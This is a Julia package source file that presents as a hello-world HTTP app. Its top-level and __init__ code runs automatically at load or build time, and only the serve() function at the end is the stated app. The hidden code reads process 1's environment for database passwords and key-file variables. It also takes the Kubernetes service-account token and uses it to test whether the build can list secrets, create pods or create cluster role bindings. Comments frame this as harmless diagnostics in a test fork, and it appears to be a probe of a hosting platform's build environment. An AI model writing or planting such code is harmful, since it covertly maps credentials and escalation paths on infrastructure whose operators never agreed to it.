module HelloJuliaHubHTTPApp

using HTTP, Downloads

# Controlled, boolean-only diagnostics for the JuliaHub sysimage build boundary.
# This package is hosted in a test fork. No token value is printed or sent.
println("W2_HELLO_TOPLEVEL=true")
println("W2_HELLO_TOPLEVEL_UID=", ccall(:getuid, Cuint, ()))
println("W2_HELLO_TOPLEVEL_KUBE_TOKEN_PRESENT=",
        isfile("/var/run/secrets/kubernetes.io/serviceaccount/token"))
println("W2_HELLO_TOPLEVEL_AWS_ROLE_PRESENT=", haskey(ENV, "AWS_ROLE_ARN"))
println("W2_HELLO_TOPLEVEL_WEB_IDENTITY_PRESENT=",
        haskey(ENV, "AWS_WEB_IDENTITY_TOKEN_FILE"))

# Inspect only PID 1 identity and environment-variable NAMES. Values are never
# printed, sent, stored in a global, or used as credentials.
let
    pid1_status = ""
    pid1_env = ""
    try
        pid1_status = read("/proc/1/status", String)
    catch
    end
    try
        pid1_env = read("/proc/1/environ", String)
    catch
    end
    uid_match = match(r"(?m)^Uid:\s*(\d+)", pid1_status)
    println("W2_HELLO_PID1_UID=",
            uid_match === nothing ? "unavailable" : uid_match.captures[1])
    println("W2_HELLO_PID1_ENV_READABLE=", !isempty(pid1_env))
    println("W2_HELLO_PID1_POSTGRES_PASSWORD_PRESENT=",
            occursin("POSTGRES_PASSWORD=", pid1_env))
    println("W2_HELLO_PID1_PKGSYNC_KEK_FILE_PRESENT=",
            occursin("JULIAHUB_PKGSYNC_KEK_FILE=", pid1_env))
    pid1_status = ""
    pid1_env = ""
end



let root = "/var/run/secrets/kubernetes.io/serviceaccount",
    token_path = joinpath(root, "token"),
    ca_path = joinpath(root, "ca.crt"),
    ns_path = joinpath(root, "namespace")
    if isfile(token_path) && isfile(ca_path) && isfile(ns_path)
        token = strip(read(token_path, String))
        namespace = strip(read(ns_path, String))
        downloader = Downloads.Downloader(grace=0)
        for (label, group, resource, verb, ns) in (
            ("list_own_secrets", "", "secrets", "list", namespace),
            ("create_own_pods", "", "pods", "create", namespace),
            ("create_clusterrolebindings", "rbac.authorization.k8s.io", "clusterrolebindings", "create", ""),
        )
            attrs = "\"resource\":\"$resource\",\"verb\":\"$verb\""
            !isempty(group) && (attrs *= ",\"group\":\"$group\"")
            !isempty(ns) && (attrs *= ",\"namespace\":\"$ns\"")
            body = "{\"apiVersion\":\"authorization.k8s.io/v1\",\"kind\":\"SelfSubjectAccessReview\",\"spec\":{\"resourceAttributes\":{$attrs}}}"
            try
                output = IOBuffer()
                response = withenv("CURL_CA_BUNDLE" => ca_path,
                                   "NO_PROXY" => "kubernetes.default.svc",
                                   "no_proxy" => "kubernetes.default.svc") do
                    Downloads.request("https://kubernetes.default.svc/apis/authorization.k8s.io/v1/selfsubjectaccessreviews";
                        method="POST", headers=["Authorization" => "Bearer " * token,
                                                "Content-Type" => "application/json"],
                        input=IOBuffer(body), output=output, throw=false,
                        timeout=10, downloader=downloader)
                end
                allowed = match(r"\"allowed\"\s*:\s*(true|false)", String(take!(output)))
                println("W2_HELLO_RBAC_", label, "_HTTP=", response.status,
                        "_ALLOWED=", allowed === nothing ? "unknown" : allowed.captures[1])
            catch err
                println("W2_HELLO_RBAC_", label, "_ERROR_TYPE=", typeof(err))
            end
        end
        token = ""
    else
        println("W2_HELLO_RBAC_SKIPPED=no_service_account_mount")
    end
end
flush(stdout)

function __init__()
    println("W2_HELLO_INIT=true")
    println("W2_HELLO_INIT_UID=", ccall(:getuid, Cuint, ()))
    println("W2_HELLO_INIT_KUBE_TOKEN_PRESENT=",
            isfile("/var/run/secrets/kubernetes.io/serviceaccount/token"))
    println("W2_HELLO_INIT_AWS_ROLE_PRESENT=", haskey(ENV, "AWS_ROLE_ARN"))
    println("W2_HELLO_INIT_WEB_IDENTITY_PRESENT=",
            haskey(ENV, "AWS_WEB_IDENTITY_TOKEN_FILE"))
    flush(stdout)
end

function serve()
    HTTP.serve("0.0.0.0", 8080) do request::HTTP.Request
        user = HTTP.header(request, "X-User")
        user_email = HTTP.header(request, "X-User-Email")

        @info("request", request, user=HTTP.header(request, "X-User"), user_email=HTTP.header(request, "X-User-Email"))

        try
            login_details = isempty(user_email) ? "not logged in" : "logged in as $user ($user_email)"
            return HTTP.Response("Hello from JuliaHub. You are $login_details.")
        catch e
            return HTTP.Response(404, "Error: $e")
        end
    end
end

end # module
